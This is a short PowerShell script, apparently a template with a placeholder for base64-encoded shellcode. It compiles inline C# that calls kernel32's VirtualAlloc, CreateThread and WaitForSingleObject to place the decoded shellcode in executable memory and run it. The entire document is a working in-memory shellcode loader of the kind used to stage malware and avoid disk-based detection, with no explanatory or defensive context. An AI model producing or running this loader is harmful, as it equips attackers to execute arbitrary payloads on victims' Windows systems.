$sc = [Convert]::FromBase64String('{{SHELLCODE_B64}}')

$code = @"
using System;
using System.Runtime.InteropServices;
public class SR {
    [DllImport("kernel32")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr s, uint t, uint p);
    [DllImport("kernel32")] public static extern IntPtr CreateThread(IntPtr a, UIntPtr s, IntPtr f, IntPtr p, uint c, IntPtr t);
    [DllImport("kernel32")] public static extern UInt32 WaitForSingleObject(IntPtr h, UInt32 ms);
    public static void Run(byte[] sc) {
        IntPtr m = VirtualAlloc(IntPtr.Zero, (UIntPtr)sc.Length, 0x3000, 0x40);
        Marshal.Copy(sc, 0, m, sc.Length);
        WaitForSingleObject(CreateThread(IntPtr.Zero, UIntPtr.Zero, m, IntPtr.Zero, 0, IntPtr.Zero), 0xFFFFFFFF);
    }
}
"@
Add-Type -TypeDefinition $code
[SR]::Run($sc)
